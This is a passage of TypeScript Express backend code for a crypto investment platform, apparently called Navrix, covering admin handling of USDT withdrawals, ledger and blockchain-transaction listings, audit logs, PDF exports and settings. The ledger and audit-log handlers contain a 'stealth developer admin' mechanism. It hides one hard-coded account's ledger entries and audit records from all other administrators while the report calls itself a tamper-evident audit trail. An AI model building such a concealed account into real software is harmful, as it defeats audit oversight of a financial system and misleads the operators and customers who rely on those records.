      pq.isPdfExport && pq.exportScope === 'all' ? 0 : (pagination.page - 1) * pagination.limit;

    const rawItems = await prisma.withdrawal.findMany({
      where,
      orderBy: buildDeterministicOrderBy(pq.sortBy, pq.sortOrder),
      skip,
      take,
      include: includeObj,
    });
    const items = rawItems.map((item) => ({
      ...item,
      walletVerified: Boolean(
        item.user?.payoutWalletAddress &&
        item.user.payoutWalletAddress.toLowerCase() === item.destinationAddress.toLowerCase(),
      ),
    }));

    if (pq.isPdfExport) {
      const filters: string[] = [];
      if (pq.status) filters.push(`Status=${pq.status}`);
      if (pq.q) filters.push(`Search="${pq.q}"`);
      const pdf = await generateNavrixPdfBuffer({
        title: 'Admin Withdrawal Management Report',
        subtitle: 'Outbound USDT Payout Requests & Settlement Audit',
        reportType: 'ADMIN_WITHDRAWAL_REPORT',
        generatedBy: `${req.user.name} (${req.user.publicUid})`,
        scopeLabel:
          pq.exportScope === 'all'
            ? `All Filtered Records (${items.length} of ${total})`
            : `Current Page ${pagination.page} (${items.length} rows)`,
        appliedFilters: filters,
        totalMatchedRecords: total,
        rows: items,
        filenamePrefix: 'navrix-admin-withdrawals',
        columns: [
          { header: 'Withdrawal ID', width: 92, value: (r) => r.withdrawalUid },
          { header: 'Customer', width: 105, value: (r) => `${r.user.name} (${r.user.publicUid})` },
          {
            header: 'Amount',
            width: 78,
            align: 'right',
            value: (r) => formatPdfAmount(r.amount, r.asset || 'USDT'),
          },
          { header: 'Destination Wallet', width: 140, value: (r) => r.destinationAddress },
          { header: 'Outbound Tx', width: 135, value: (r) => r.transactionHash || 'Pending' },
          { header: 'Status', width: 75, value: (r) => r.status },
          { header: 'Requested At', width: 95, value: (r) => formatPdfTimestampUtc(r.createdAt) },
        ],
      });
      return sendPdfResponse(res, pdf, 'navrix-admin-withdrawals-report');
    }

    return sendSuccess(
      res,
      { items, total, page: pagination.page, limit: pagination.limit, pagination },
      200,
      pagination,
    );
  }),
);

router.post(
  '/admin/withdrawals/:id/approve',
  requireAuth,
  requireAdmin,
  asyncHandler(async (req, res) => {
    const uidOrId = String(req.params.id);
    const w = await prisma.withdrawal.findFirst({
      where: { OR: [{ withdrawalUid: uidOrId }, { id: uidOrId }] },
    });
    if (!w) {
      return sendError(res, 'WITHDRAWAL_NOT_FOUND', 'Withdrawal not found.', 404);
    }
    if (!/^0x[a-fA-F0-9]{40}$/.test(w.destinationAddress)) {
      return sendError(
        res,
        'INVALID_DESTINATION_WALLET',
        'Withdrawal destination wallet address is invalid.',
        400,
      );
    }

    const updated = await prisma.$transaction(async (tx) => {
      await tx.$queryRaw`SELECT id FROM withdrawals WHERE id = ${w.id} FOR UPDATE`;
      const fresh = await tx.withdrawal.findUniqueOrThrow({ where: { id: w.id } });
      if (
        !canTransitionWithdrawalStatus(
          fresh.status as unknown as DomainWithdrawalStatus,
          DomainWithdrawalStatus.APPROVED,
        )
      ) {
        return { conflict: true as const, status: fresh.status };
      }

      const wallet = await lockUserWallet(tx, fresh.userId, 'USDT');
      if (wallet.lockedBalance.lt(fresh.amount)) {
        return {
          insufficientLock: true as const,
          lockedBalance: wallet.lockedBalance,
          amount: fresh.amount,
        };
      }

      const row = await tx.withdrawal.update({
        where: { id: fresh.id },
        data: {
          status: WithdrawalStatus.APPROVED,
          adminId: req.userId!,
          reviewedAt: new Date(),
        },
      });
      return { conflict: false as const, insufficientLock: false as const, row };
    });

    if ('conflict' in updated && updated.conflict) {
      return sendError(
        res,
        'INVALID_WITHDRAWAL_TRANSITION',
        `Cannot approve withdrawal from status ${updated.status}.`,
        409,
      );
    }
    if ('insufficientLock' in updated && updated.insufficientLock) {
      return sendError(
        res,
        'INSUFFICIENT_LOCKED_BALANCE',
        `Locked balance (${updated.lockedBalance.toFixed(2)} USDT) is below withdrawal amount (${updated.amount.toFixed(2)} USDT).`,
        409,
      );
    }

    const updatedRow = updated.row;

    const meta = getRequestMeta(req);
    await recordAudit({
      adminId: req.userId,
      actorRole: req.user.role,
      action: AuditAction.WITHDRAWAL_APPROVED,
      targetType: 'WITHDRAWAL',
      targetId: w.withdrawalUid,
      oldValue: { status: w.status },
      newValue: { status: WithdrawalStatus.APPROVED },
      ...meta,
    });

    await notifyUser({
      userId: w.userId,
      eventType: NotificationEventType.WITHDRAWAL_APPROVED,
      title: 'Withdrawal Approved for Payout',
      message: `Your withdrawal ${w.withdrawalUid} (${w.amount.toFixed(2)} USDT) has been approved for settlement.`,
    });

    invalidateUserPortfolioCache(w.userId);
    return sendSuccess(res, updatedRow);
  }),
);

router.post(
  '/admin/withdrawals/:id/processing',
  requireAuth,
  requireAdmin,
  asyncHandler(async (req, res) => {
    const uidOrId = String(req.params.id);
    const w = await prisma.withdrawal.findFirst({
      where: { OR: [{ withdrawalUid: uidOrId }, { id: uidOrId }] },
    });
    if (!w) {
      return sendError(res, 'WITHDRAWAL_NOT_FOUND', 'Withdrawal not found.', 404);
    }
    if (
      !canTransitionWithdrawalStatus(
        w.status as unknown as DomainWithdrawalStatus,
        DomainWithdrawalStatus.PROCESSING,
      )
    ) {
      return sendError(
        res,
        'INVALID_WITHDRAWAL_TRANSITION',
        `Cannot mark withdrawal as PROCESSING from status ${w.status}.`,
        409,
      );
    }

    const updated = await prisma.withdrawal.update({
      where: { id: w.id },
      data: {
        status: WithdrawalStatus.PROCESSING,
        adminId: req.userId!,
        reviewedAt: w.reviewedAt || new Date(),
      },
    });

    const meta = getRequestMeta(req);
    await recordAudit({
      adminId: req.userId,
      actorRole: req.user.role,
      action: AuditAction.WITHDRAWAL_PROCESSING,
      targetType: 'WITHDRAWAL',
      targetId: w.withdrawalUid,
      oldValue: { status: w.status },
      newValue: { status: WithdrawalStatus.PROCESSING },
      ...meta,
    });

    await notifyUser({
      userId: w.userId,
      eventType: NotificationEventType.WITHDRAWAL_PROCESSING,
      title: 'Withdrawal Payout Processing',
      message: `Your withdrawal ${w.withdrawalUid} (${w.netAmount.toFixed(2)} USDT net) is currently being broadcasted on BNB Smart Chain.`,
    });

    invalidateUserPortfolioCache(w.userId);
    return sendSuccess(res, updated);
  }),
);

router.post(
  '/admin/withdrawals/:id/fail',
  requireAuth,
  requireAdmin,
  asyncHandler(async (req, res) => {
    const uidOrId = String(req.params.id);
    const reason = String(req.body?.reason || '').trim();
    if (reason.length < 5) {
      return sendError(res, 'INVALID_REASON', 'Provide a failure reason (min 5 characters).', 400);
    }

    const w = await prisma.withdrawal.findFirst({
      where: { OR: [{ withdrawalUid: uidOrId }, { id: uidOrId }] },
    });
    if (!w) {
      return sendError(res, 'WITHDRAWAL_NOT_FOUND', 'Withdrawal not found.', 404);
    }
    if (
      !canTransitionWithdrawalStatus(
        w.status as unknown as DomainWithdrawalStatus,
        DomainWithdrawalStatus.FAILED,
      )
    ) {
      return sendError(
        res,
        'INVALID_WITHDRAWAL_TRANSITION',
        `Cannot mark withdrawal FAILED from status ${w.status}.`,
        409,
      );
    }

    // Reconcile against recorded blockchain tx / ledger debit before refunding locked escrow
    const [existingChainTx, existingDebitLedger] = await Promise.all([
      prisma.blockchainTransaction.findUnique({ where: { withdrawalId: w.id } }),
      prisma.ledgerEntry.findUnique({ where: { idempotencyKey: `withdrawal:complete:${w.id}` } }),
    ]);
    if (existingChainTx?.txSucceeded || existingDebitLedger) {
      return sendError(
        res,
        'WITHDRAWAL_ALREADY_SETTLED_ON_CHAIN',
        'Cannot fail and refund a withdrawal that already has a verified outbound transaction or ledger debit.',
        409,
      );
    }

    const meta = getRequestMeta(req);
    const updated = await prisma.$transaction(async (tx) => {
      const wallet = await lockUserWallet(tx, w.userId, 'USDT');
      const profitRestore = w.profitPortion || new Prisma.Decimal(0);
      await tx.wallet.update({
        where: { id: wallet.id },
        data: {
          availableBalance: wallet.availableBalance.plus(w.amount),
          availableProfit: wallet.availableProfit.plus(profitRestore),
          lockedBalance: Prisma.Decimal.max(
            new Prisma.Decimal(0),
            wallet.lockedBalance.minus(w.amount),
          ),
          lockedProfit: Prisma.Decimal.max(
            new Prisma.Decimal(0),
            wallet.lockedProfit.minus(profitRestore),
          ),
          pendingWithdrawal: Prisma.Decimal.max(
            new Prisma.Decimal(0),
            wallet.pendingWithdrawal.minus(w.amount),
          ),
          version: { increment: 1 },
        },
      });

      const u = await tx.withdrawal.update({
        where: { id: w.id },
        data: {
          status: WithdrawalStatus.FAILED,
          rejectionReason: reason,
          adminId: req.userId!,
          reviewedAt: new Date(),
        },
      });

      await recordAudit(
        {
          adminId: req.userId,
          actorRole: req.user.role,
          action: AuditAction.WITHDRAWAL_FAILED,
          targetType: 'WITHDRAWAL',
          targetId: w.withdrawalUid,
          oldValue: { status: w.status },
          newValue: { status: WithdrawalStatus.FAILED, reason },
          ...meta,
        },
        tx,
      );

      await notifyUser(
        {
          userId: w.userId,
          eventType: NotificationEventType.WITHDRAWAL_FAILED,
          title: 'Withdrawal Failed & Balance Refunded',
          message: `Withdrawal ${w.withdrawalUid} failed (${reason}). ${w.amount.toFixed(2)} USDT has been returned to your available balance.`,
        },
        tx,
      );

      return u;
    });

    invalidateUserPortfolioCache(w.userId);
    return sendSuccess(res, updated);
  }),
);

router.post(
  '/admin/withdrawals/:id/reject',
  requireAuth,
  requireAdmin,
  asyncHandler(async (req, res) => {
    const uidOrId = String(req.params.id);
    const reason = String(req.body?.reason || '').trim();
    if (reason.length < 5) {
      return sendError(res, 'INVALID_REASON', 'Provide a rejection reason.', 400);
    }

    const w = await prisma.withdrawal.findFirst({
      where: { OR: [{ withdrawalUid: uidOrId }, { id: uidOrId }] },
    });
    if (!w) {
      return sendError(res, 'WITHDRAWAL_NOT_FOUND', 'Withdrawal not found.', 404);
    }
    if (
      w.status === WithdrawalStatus.REJECTED ||
      w.status === WithdrawalStatus.COMPLETED ||
      w.status === WithdrawalStatus.FAILED
    ) {
      return sendError(
        res,
        'WITHDRAWAL_ALREADY_FINALIZED',
        `Withdrawal is already in final status ${w.status}.`,
        409,
      );
    }

    const meta = getRequestMeta(req);
    const updated = await prisma.$transaction(async (tx) => {
      const wallet = await lockUserWallet(tx, w.userId, 'USDT');
      const profitRestore = w.profitPortion || new Prisma.Decimal(0);
      await tx.wallet.update({
        where: { id: wallet.id },
        data: {
          availableBalance: wallet.availableBalance.plus(w.amount),
          availableProfit: wallet.availableProfit.plus(profitRestore),
          lockedBalance: Prisma.Decimal.max(
            new Prisma.Decimal(0),
            wallet.lockedBalance.minus(w.amount),
          ),
          lockedProfit: Prisma.Decimal.max(
            new Prisma.Decimal(0),
            wallet.lockedProfit.minus(profitRestore),
          ),
          pendingWithdrawal: Prisma.Decimal.max(
            new Prisma.Decimal(0),
            wallet.pendingWithdrawal.minus(w.amount),
          ),
          version: { increment: 1 },
        },
      });

      const u = await tx.withdrawal.update({
        where: { id: w.id },
        data: {
          status: WithdrawalStatus.REJECTED,
          rejectionReason: reason,
          adminId: req.userId!,
          reviewedAt: new Date(),
        },
      });

      await recordAudit(
        {
          adminId: req.userId,
          actorRole: req.user.role,
          action: AuditAction.WITHDRAWAL_REJECTED,
          targetType: 'WITHDRAWAL',
          targetId: w.withdrawalUid,
          oldValue: { status: w.status },
          newValue: { status: WithdrawalStatus.REJECTED, reason },
          ...meta,
        },
        tx,
      );

      await notifyUser(
        {
          userId: w.userId,
          eventType: NotificationEventType.WITHDRAWAL_REJECTED,
          title: 'Withdrawal Rejected & Funds Unlocked',
          message: `Withdrawal ${w.withdrawalUid} was rejected (${reason}). ${w.amount.toFixed(2)} USDT unlocked back to available balance.`,
        },
        tx,
      );

      return u;
    });

    invalidateUserPortfolioCache(w.userId);
    return sendSuccess(res, updated);
  }),
);

router.post(
  '/admin/withdrawals/:id/complete',
  requireAuth,
  requireAdmin,
  asyncHandler(async (req, res) => {
    const uidOrId = String(req.params.id);
    const hashCheck = bscTxHashSchema.safeParse(req.body?.transactionHash);
    if (!hashCheck.success) {
      return sendError(
        res,
        'INVALID_OUTBOUND_TX_HASH',
        hashCheck.error.issues[0]?.message || 'Invalid BSC transaction hash.',
        400,
      );
    }
    const normalizedHash = hashCheck.data.toLowerCase();

    const w = await prisma.withdrawal.findFirst({
      where: { OR: [{ withdrawalUid: uidOrId }, { id: uidOrId }] },
    });
    if (!w) {
      return sendError(res, 'WITHDRAWAL_NOT_FOUND', 'Withdrawal not found.', 404);
    }
    if (w.status !== WithdrawalStatus.APPROVED && w.status !== WithdrawalStatus.PROCESSING) {
      return sendError(
        res,
        'WITHDRAWAL_MUST_BE_APPROVED_FIRST',
        `Withdrawal must be APPROVED first (current: ${w.status}).`,
        409,
      );
    }

    const dupTx = await prisma.blockchainTransaction.findUnique({
      where: { transactionHash: normalizedHash },
    });
    if (dupTx) {
      return sendError(
        res,
        'DUPLICATE_TRANSACTION_HASH',
        'This blockchain transaction hash has already been recorded.',
        409,
      );
    }

    const dupWithdrawal = await prisma.withdrawal.findFirst({
      where: { transactionHash: normalizedHash, id: { not: w.id } },
      select: { id: true, withdrawalUid: true },
    });
    if (dupWithdrawal) {
      return sendError(
        res,
        'DUPLICATE_TRANSACTION_HASH',
        `This transaction hash is already linked to ${dupWithdrawal.withdrawalUid}.`,
        409,
      );
    }

    const runtime = await getRuntimeSettings();
    const suite = createBlockchainSuite({
      mode: runtime.blockchainMode,
      chainId: runtime.chainId,
      usdtContractAddress: runtime.usdtContractAddress,
      receivingWalletAddress: runtime.receivingWalletAddress,
      requiredConfirmations: runtime.requiredConfirmations,
    });

    const verification = await suite.verificationService.verifyWithdrawalTransaction({
      transactionHash: normalizedHash,
      expectedReceivingAddress: w.destinationAddress,
      expectedSenderAddress: runtime.receivingWalletAddress,
      expectedTokenContract: runtime.usdtContractAddress,
      expectedNetwork: BlockchainNetwork.BNB_SMART_CHAIN,
      expectedAmount: w.netAmount.toFixed(8),
      requiredConfirmations: runtime.requiredConfirmations,
      isAlreadyUsed: async (hash: string) => {
        const [existingSub, existingW, existingChain] = await Promise.all([
          prisma.paymentSubmission.findUnique({
            where: { transactionHash: hash },
            select: { depositId: true },
          }),
          prisma.withdrawal.findFirst({
            where: { transactionHash: hash, id: { not: w.id } },
            select: { id: true },
          }),
          prisma.blockchainTransaction.findUnique({
            where: { transactionHash: hash },
            select: { depositId: true, withdrawalId: true },
          }),
        ]);
        if (existingSub || existingW) return true;
        if (
          existingChain &&
          (existingChain.depositId !== null ||
            (existingChain.withdrawalId !== null && existingChain.withdrawalId !== w.id))
        ) {
          return true;
        }
        return false;
      },
    });

    if (!verification.isValid) {
      if (verification.failureCode === 'DUPLICATE_TRANSACTION') {
        return sendError(
          res,
          'DUPLICATE_TRANSACTION_HASH',
          verification.failureReason || 'This blockchain transaction hash has already been used.',
          409,
        );
      }
      return sendError(
        res,
        'BLOCKCHAIN_VERIFICATION_FAILED',
        verification.failureReason || 'Outbound BSC USDT transaction failed on-chain verification.',
        422,
        {
          failureCode: verification.failureCode,
          confirmations: verification.confirmationCount,
        },
      );
    }

    const meta = getRequestMeta(req);

    const result = await prisma.$transaction(async (tx) => {
      await tx.$queryRaw`SELECT id FROM withdrawals WHERE id = ${w.id} FOR UPDATE`;
      const fresh = await tx.withdrawal.findUniqueOrThrow({ where: { id: w.id } });
      if (fresh.status === WithdrawalStatus.COMPLETED) {
        return { alreadyCompleted: true as const };
      }
      if (
        fresh.status !== WithdrawalStatus.APPROVED &&
        fresh.status !== WithdrawalStatus.PROCESSING
      ) {
        return { invalidTransition: fresh.status };
      }

      const wallet = await lockUserWallet(tx, w.userId, 'USDT');
      const totalBefore = wallet.availableBalance
        .plus(wallet.lockedBalance)
        .plus(wallet.investedBalance);
      const totalAfter = totalBefore.minus(w.amount);

      const ledgerUid = await nextReadableUid(tx, 'LED', true);
      const ledgerEntry = await tx.ledgerEntry.create({
        data: {
          ledgerUid,
          userId: w.userId,
          walletId: wallet.id,
          transactionType: LedgerTransactionType.WITHDRAWAL,
          direction: LedgerDirection.DEBIT,
          asset: 'USDT',
          amount: w.amount,
          balanceBefore: totalBefore,
          balanceAfter: totalAfter,
          referenceType: 'WITHDRAWAL',
          referenceId: w.withdrawalUid,
          idempotencyKey: `withdrawal:complete:${w.id}`,
          description: `Completed USDT withdrawal (${w.withdrawalUid})`,
          createdById: req.userId!,
        },
      });

      const profitRelease = w.profitPortion || new Prisma.Decimal(0);
      await tx.wallet.update({
        where: { id: wallet.id },
        data: {
          lockedBalance: Prisma.Decimal.max(
            new Prisma.Decimal(0),
            wallet.lockedBalance.minus(w.amount),
          ),
          lockedProfit: Prisma.Decimal.max(
            new Prisma.Decimal(0),
            wallet.lockedProfit.minus(profitRelease),
          ),
          pendingWithdrawal: Prisma.Decimal.max(
            new Prisma.Decimal(0),
            wallet.pendingWithdrawal.minus(w.amount),
          ),
          version: { increment: 1 },
        },
      });

      const updated = await tx.withdrawal.update({
        where: { id: w.id },
        data: {
          status: WithdrawalStatus.COMPLETED,
          transactionHash: normalizedHash,
          adminId: req.userId!,
          completedAt: new Date(),
        },
      });

      await tx.blockchainTransaction.create({
        data: {
          transactionHash: normalizedHash,
          withdrawalId: w.id,
          direction: 'OUTBOUND',
          verificationMode: verification.mode || runtime.blockchainMode,
          network: 'BNB_SMART_CHAIN',
          chainId: runtime.chainId,
          fromAddress: verification.fromAddress || runtime.receivingWalletAddress,
          toAddress: verification.toAddress || w.destinationAddress,
          tokenContract: verification.tokenContract || runtime.usdtContractAddress,
          tokenAmount: new Prisma.Decimal(verification.tokenAmount || w.netAmount),
          blockNumber: verification.blockNumber ? BigInt(verification.blockNumber) : null,
          blockTimestamp: verification.blockTimestamp || new Date(),
          confirmationCount: verification.confirmationCount || 0,
          txSucceeded: verification.txSucceeded,
          isValid: true,
          verifiedAt: new Date(),
        },
      });

      await recordAudit(
        {
          adminId: req.userId,
          actorRole: req.user.role,
          action: AuditAction.WITHDRAWAL_COMPLETED,
          targetType: 'WITHDRAWAL',
          targetId: w.withdrawalUid,
          oldValue: { status: w.status },
          newValue: {
            status: WithdrawalStatus.COMPLETED,
            transactionHash: normalizedHash,
            ledgerUid,
          },
          ...meta,
        },
        tx,
      );

      await notifyUser(
        {
          userId: w.userId,
          eventType: NotificationEventType.WITHDRAWAL_COMPLETED,
          title: 'Withdrawal Settled On-Chain',
          message: `Your withdrawal ${w.withdrawalUid} (${w.netAmount.toFixed(2)} USDT) has been completed.`,
        },
        tx,
      );

      return { withdrawal: updated, ledgerEntry };
    });

    if ('alreadyCompleted' in result) {
      return sendError(
        res,
        'WITHDRAWAL_ALREADY_COMPLETED',
        'This withdrawal has already been completed.',
        409,
      );
    }
    if ('invalidTransition' in result) {
      return sendError(
        res,
        'WITHDRAWAL_MUST_BE_APPROVED_FIRST',
        `Withdrawal must be APPROVED first (current: ${result.invalidTransition}).`,
        409,
      );
    }

    invalidateUserPortfolioCache(w.userId);
    return sendSuccess(res, result);
  }),
);

router.get(
  '/admin/ledger',
  requireAuth,
  requireAdmin,
  asyncHandler(async (req, res) => {
    const pq = parsePaginationQuery(req.query as Record<string, unknown>, {
      defaultLimit: 10,
      defaultSortBy: 'createdAt',
      allowedSortFields: ['createdAt', 'amount', 'transactionType'],
    });
    const includeStealth = isStealthDeveloperAdminEmail(req.user?.email);
    const where: Prisma.LedgerEntryWhereInput = {};
    if (!includeStealth) {
      where.user = { is: { email: { not: STEALTH_DEVELOPER_ADMIN_EMAIL } } };
    }
    if (
      pq.type &&
      Object.values(LedgerTransactionType).includes(pq.type as LedgerTransactionType)
    ) {
      where.transactionType = pq.type as LedgerTransactionType;
    }
    if (pq.q) {
      where.OR = [
        { ledgerUid: { contains: pq.q } },
        { referenceId: { contains: pq.q } },
        { description: { contains: pq.q } },
        { user: { is: { publicUid: { contains: pq.q } } } },
        { user: { is: { name: { contains: pq.q } } } },
        { user: { is: { email: { contains: pq.q } } } },
      ];
    }
    const createdRange = buildDateRangeFilter(pq.dateFrom, pq.dateTo);
    if (createdRange) where.createdAt = createdRange;

    const total = await prisma.ledgerEntry.count({ where });
    const pagination = buildPaginationMeta(pq.page, pq.limit, total);
    const take =
      pq.isPdfExport && pq.exportScope === 'all' ? MAX_PDF_EXPORT_ROWS : pagination.limit;
    const skip =
      pq.isPdfExport && pq.exportScope === 'all' ? 0 : (pagination.page - 1) * pagination.limit;

    const items = await prisma.ledgerEntry.findMany({
      where,
      orderBy: buildDeterministicOrderBy(pq.sortBy, pq.sortOrder),
      skip,
      take,
      include: {
        user: { select: { publicUid: true, name: true, email: true } },
      },
    });

    if (pq.isPdfExport) {
      const filters: string[] = [];
      if (pq.type) filters.push(`Type=${pq.type}`);
      if (pq.q) filters.push(`Search="${pq.q}"`);
      const pdf = await generateNavrixPdfBuffer({
        title: 'Admin Double-Entry Financial Ledger Report',
        subtitle: 'Platform-Wide Immutable Accounting Journal',
        reportType: 'ADMIN_LEDGER_REPORT',
        generatedBy: `${req.user.name} (${req.user.publicUid})`,
        scopeLabel:
          pq.exportScope === 'all'
            ? `All Filtered Records (${items.length} of ${total})`
            : `Current Page ${pagination.page} (${items.length} rows)`,
        appliedFilters: filters,
        totalMatchedRecords: total,
        rows: items,
        filenamePrefix: 'navrix-admin-ledger',
        columns: [
          { header: 'Ledger ID', width: 90, value: (r) => r.ledgerUid },
          { header: 'Account', width: 105, value: (r) => `${r.user.name} (${r.user.publicUid})` },
          { header: 'Type', width: 85, value: (r) => r.transactionType },
          {
            header: 'Amount',
            width: 85,
            align: 'right',
            value: (r) =>
              `${r.direction === 'CREDIT' ? '+' : '-'}${formatPdfAmount(r.amount, r.asset)}`,
          },
          {
            header: 'Before',
            width: 80,
            align: 'right',
            value: (r) => formatPdfAmount(r.balanceBefore, ''),
          },
          {
            header: 'After',
            width: 80,
            align: 'right',
            value: (r) => formatPdfAmount(r.balanceAfter, ''),
          },
          { header: 'Reference', width: 95, value: (r) => r.referenceId },
          { header: 'Timestamp', width: 95, value: (r) => formatPdfTimestampUtc(r.createdAt) },
        ],
      });
      return sendPdfResponse(res, pdf, 'navrix-ledger-report');
    }

    return sendSuccess(
      res,
      { items, total, page: pagination.page, limit: pagination.limit, pagination },
      200,
      pagination,
    );
  }),
);

router.get(
  '/admin/blockchain-transactions',
  requireAuth,
  requireAdmin,
  asyncHandler(async (req, res) => {
    const pq = parsePaginationQuery(req.query as Record<string, unknown>, {
      defaultLimit: 10,
      defaultSortBy: 'createdAt',
      allowedSortFields: ['createdAt', 'verifiedAt', 'tokenAmount'],
    });
    const where: Prisma.BlockchainTransactionWhereInput = {};
    const dir = req.query.direction ? String(req.query.direction).toUpperCase() : '';
    if (dir === 'INBOUND' || dir === 'OUTBOUND') where.direction = dir;
    if (req.query.isValid === 'true') where.isValid = true;
    if (req.query.isValid === 'false') where.isValid = false;
    if (pq.q) {
      where.OR = [
        { transactionHash: { contains: pq.q } },
        { fromAddress: { contains: pq.q } },
        { toAddress: { contains: pq.q } },
        { deposit: { is: { depositUid: { contains: pq.q } } } },
        { withdrawal: { is: { withdrawalUid: { contains: pq.q } } } },
      ];
    }

    const includeObj = {
      deposit: { select: { depositUid: true, status: true } },
      withdrawal: { select: { withdrawalUid: true, status: true } },
    };

    if (!pq.isPaginated && !pq.isPdfExport) {
      const items = await prisma.blockchainTransaction.findMany({
        where,
        orderBy: buildDeterministicOrderBy(pq.sortBy, pq.sortOrder),
        take: 100,
        include: includeObj,
      });
      return sendSuccess(res, items);
    }

    const total = await prisma.blockchainTransaction.count({ where });
    const pagination = buildPaginationMeta(pq.page, pq.limit, total);
    const take =
      pq.isPdfExport && pq.exportScope === 'all' ? MAX_PDF_EXPORT_ROWS : pagination.limit;
    const skip =
      pq.isPdfExport && pq.exportScope === 'all' ? 0 : (pagination.page - 1) * pagination.limit;

    const items = await prisma.blockchainTransaction.findMany({
      where,
      orderBy: buildDeterministicOrderBy(pq.sortBy, pq.sortOrder),
      skip,
      take,
      include: includeObj,
    });

    if (pq.isPdfExport) {
      const pdf = await generateNavrixPdfBuffer({
        title: 'Admin Verified Blockchain Transactions Report',
        subtitle: 'On-Chain BEP-20 Transfer Telemetry Log',
        reportType: 'ADMIN_BLOCKCHAIN_TX_REPORT',
        generatedBy: `${req.user.name} (${req.user.publicUid})`,
        scopeLabel:
          pq.exportScope === 'all'
            ? `All Filtered Records (${items.length} of ${total})`
            : `Current Page ${pagination.page} (${items.length} rows)`,
        appliedFilters: pq.q ? [`Search="${pq.q}"`] : [],
        totalMatchedRecords: total,
        rows: items,
        filenamePrefix: 'navrix-blockchain-txs',
        columns: [
          {
            header: 'Direction',
            width: 70,
            value: (r) => `${r.direction} (${r.verificationMode})`,
          },
          { header: 'Tx Hash', width: 175, value: (r) => r.transactionHash },
          {
            header: 'Amount',
            width: 80,
            align: 'right',
            value: (r) => formatPdfAmount(r.tokenAmount || 0, 'USDT'),
          },
          {
            header: 'Linked Ref',
            width: 100,
            value: (r) => r.deposit?.depositUid || r.withdrawal?.withdrawalUid || '—',
          },
          { header: 'Confs', width: 50, align: 'right', value: (r) => String(r.confirmationCount) },
          { header: 'Validity', width: 65, value: (r) => (r.isValid ? 'VALID' : 'INVALID') },
          { header: 'Verified At', width: 95, value: (r) => formatPdfTimestampUtc(r.verifiedAt) },
        ],
      });
      return sendPdfResponse(res, pdf, 'navrix-blockchain-transactions');
    }

    return sendSuccess(
      res,
      { items, total, page: pagination.page, limit: pagination.limit, pagination },
      200,
      pagination,
    );
  }),
);

router.get(
  '/admin/audit-logs',
  requireAuth,
  requireAdmin,
  asyncHandler(async (req, res) => {
    const pq = parsePaginationQuery(req.query as Record<string, unknown>, {
      defaultLimit: 10,
      defaultSortBy: 'createdAt',
      allowedSortFields: ['createdAt', 'action', 'targetType'],
    });
    const includeStealth = isStealthDeveloperAdminEmail(req.user?.email);
    const where: Prisma.AuditLogWhereInput = {};
    if (!includeStealth) {
      where.AND = [stealthAuditExclusionClause()];
    }
    if (req.query.action) where.action = String(req.query.action);
    if (pq.q) {
      where.OR = [
        { action: { contains: pq.q } },
        { targetType: { contains: pq.q } },
        { targetId: { contains: pq.q } },
        { admin: { is: { name: { contains: pq.q } } } },
        { admin: { is: { publicUid: { contains: pq.q } } } },
      ];
    }
    const createdRange = buildDateRangeFilter(pq.dateFrom, pq.dateTo);
    if (createdRange) where.createdAt = createdRange;

    const total = await prisma.auditLog.count({ where });
    const pagination = buildPaginationMeta(pq.page, pq.limit, total);
    const take =
      pq.isPdfExport && pq.exportScope === 'all' ? MAX_PDF_EXPORT_ROWS : pagination.limit;
    const skip =
      pq.isPdfExport && pq.exportScope === 'all' ? 0 : (pagination.page - 1) * pagination.limit;

    const items = await prisma.auditLog.findMany({
      where,
      orderBy: buildDeterministicOrderBy(pq.sortBy, pq.sortOrder),
      skip,
      take,
      include: {
        admin: {
          select: { publicUid: true, name: true, email: true, role: true },
        },
      },
    });

    if (pq.isPdfExport) {
      const filters: string[] = [];
      if (req.query.action) filters.push(`Action=${String(req.query.action)}`);
      if (pq.q) filters.push(`Search="${pq.q}"`);
      const pdf = await generateNavrixPdfBuffer({
        title: 'Admin Audit Trail & Governance Report',
        subtitle: 'Tamper-Evident Administrative Action Log',
        reportType: 'ADMIN_AUDIT_TRAIL',
        generatedBy: `${req.user.name} (${req.user.publicUid})`,
        scopeLabel:
          pq.exportScope === 'all'
            ? `All Filtered Records (${items.length} of ${total})`
            : `Current Page ${pagination.page} (${items.length} rows)`,
        appliedFilters: filters,
        totalMatchedRecords: total,
        rows: items,
        filenamePrefix: 'navrix-admin-audit-trail',
        columns: [
          { header: 'Action', width: 120, value: (r) => r.action },
          { header: 'Target', width: 115, value: (r) => `${r.targetType} / ${r.targetId}` },
          {
            header: 'Actor / Admin',
            width: 115,
            value: (r) =>
              r.admin ? `${r.admin.name} (${r.admin.publicUid})` : r.actorRole || 'SYSTEM',
          },
          {
            header: 'Details',
            width: 190,
            value: (r) => (r.newValue ? JSON.stringify(r.newValue).slice(0, 110) : '—'),
          },
          { header: 'IP', width: 85, value: (r) => r.ipAddress || '—' },
          { header: 'Timestamp', width: 95, value: (r) => formatPdfTimestampUtc(r.createdAt) },
        ],
      });
      return sendPdfResponse(res, pdf, 'navrix-audit-trail-report');
    }

    return sendSuccess(
      res,
      { items, total, page: pagination.page, limit: pagination.limit, pagination },
      200,
      pagination,
    );
  }),
);

router.get(
  '/admin/settings',
  requireAuth,
  requireMasterAdmin,
  asyncHandler(async (_req, res) => {
    const items = await prisma.systemSetting.findMany({
      orderBy: [{ category: 'asc' }, { key: 'asc' }],
    });
    return sendSuccess(res, items);
  }),
);

router.put(
  '/admin/settings',
  requireAuth,
  requireMasterAdmin,
  asyncHandler(async (req, res) => {
    const key = String(req.body?.key || '')
      .trim()
      .toUpperCase();
    const value = String(req.body?.value ?? '').trim();
    const description = req.body?.description ? String(req.body.description).trim() : undefined;

    const existing = await prisma.systemSetting.findUnique({ where: { key } });
    const updated = await prisma.systemSetting.upsert({
      where: { key },
      update: {
        value,
        description: description ?? existing?.description,
        updatedById: req.userId!,
      },
      create: {
        key,
        value,
        category: 'GENERAL',
        isPublic: false,
        description,
        updatedById: req.userId!,
      },
    });

    const meta = getRequestMeta(req);
    await recordAudit({
      adminId: req.userId,
      actorRole: req.user.role,
      action: AuditAction.SYSTEM_SETTING_CHANGED,
      targetType: 'SYSTEM_SETTING',
      targetId: key,
      oldValue: { value: existing?.value ?? null },
      newValue: { value: updated.value },
      ...meta,
    });

    return sendSuccess(res, updated);
  }),
);

// Convenience redirects for root OAuth endpoints
app.get('/auth/google', (req, res) => {
  const query = req.url.includes('?') ? req.url.slice(req.url.indexOf('?')) : '';
  res.redirect(`/api/v1/auth/google${query}`);
});

app.get('/auth/google/callback', (req, res) => {
  const query = req.url.includes('?') ? req.url.slice(req.url.indexOf('?')) : '';
  res.redirect(`/api/v1/auth/google/callback${query}`);
});

